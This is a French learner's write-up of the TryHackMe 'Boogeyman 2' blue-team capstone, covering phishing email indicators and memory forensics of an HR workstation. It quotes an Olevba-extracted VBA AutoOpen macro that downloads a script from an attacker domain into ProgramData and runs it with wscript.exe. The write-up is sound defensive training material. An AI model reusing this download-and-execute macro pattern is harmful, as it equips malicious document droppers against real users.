# Boogeyman 2 — SOC Level 1 Capstone (TryHackMe)

**Catégorie :** Blue Team / SOC / DFIR & Memory Forensics  
**Date de complétion :** 11/12/2026  
**Lien :** https://tryhackme.com/room/boogeyman2  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

Second volet du capstone **Boogeyman**, après l’attaque initiale contrée dans la première room. Le groupe **Boogeyman** revient avec des **TTPs améliorés** et cible cette fois le service **RH** de Quick Logistics LLC : `Maxine`, spécialiste RH, reçoit un faux email de candidature avec un CV malveillant. Deux artefacts sont fournis : `Resume - Application for Junior IT Analyst Role.eml` (email de phishing) et `WKSTN-2961.raw` (dump mémoire de la station compromise). L’objectif est de reconstruire **toute la chaîne d’attaque à partir de la mémoire volatile** : macro VBA, dropper JavaScript, payload C2, connexion sortante et **persistance furtive via une tâche planifiée et le registre Windows**. La room introduit **Volatility** et **Olevba** comme outils centraux, et illustre une technique de **fileless malware** où le payload final est stocké encodé en Base64 dans le registre, jamais sur disque.

---

## 🧠 Ce que j'ai appris

### Le scénario : une attaque qui a évolué

La première campagne ciblait la finance (Julianne Westcott). Boogeyman 2 cible les **RH** avec un leurre différent (candidature spontanée), mais la logique reste la même : **email crédible → pièce jointe malveillante → exécution furtive → C2 → persistance**. Ce qui change, c’est le degré de furtivité : le payload final n’est **pas un fichier** mais une chaîne Base64 dans le registre, ce qui le rend invisible à l’antivirus classique.

### Phase 1 — Analyse de l’email (Task 2)

| Élément | Valeur |
|---|---|
| **Expéditeur** | `westaylor23@outlook.com` |
| **Victime** | `maxine.beck@quicklogisticsorg.onmicrosoft.com` |
| **Pièce jointe** | `Resume_WesleyTaylor.doc` |
| **Hash MD5** | `52c4384a0b9e248b95804352ebec6c5b` |

L’email se présente comme une candidature pour un poste d’analyste IT junior — un leurre classique pour un service RH. La pièce jointe est un **document Word legacy `.doc`**, format qui supporte les macros VBA et qui est souvent moins contrôlé que les `.docx`.

### Phase 2 — Analyse de la macro avec Olevba

L’analyse du `.doc` avec **Olevba** révèle une macro `AutoOpen` qui s’exécute automatiquement à l’ouverture :

```vba
Sub AutoOpen()
    spath = "C:\ProgramData\"
    ' téléchargement via Microsoft.XMLHTTP
    xHttp.Open "GET", "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png", False
    ' écriture du contenu dans C:\ProgramData\update.js
    ' exécution via wscript.exe
End Sub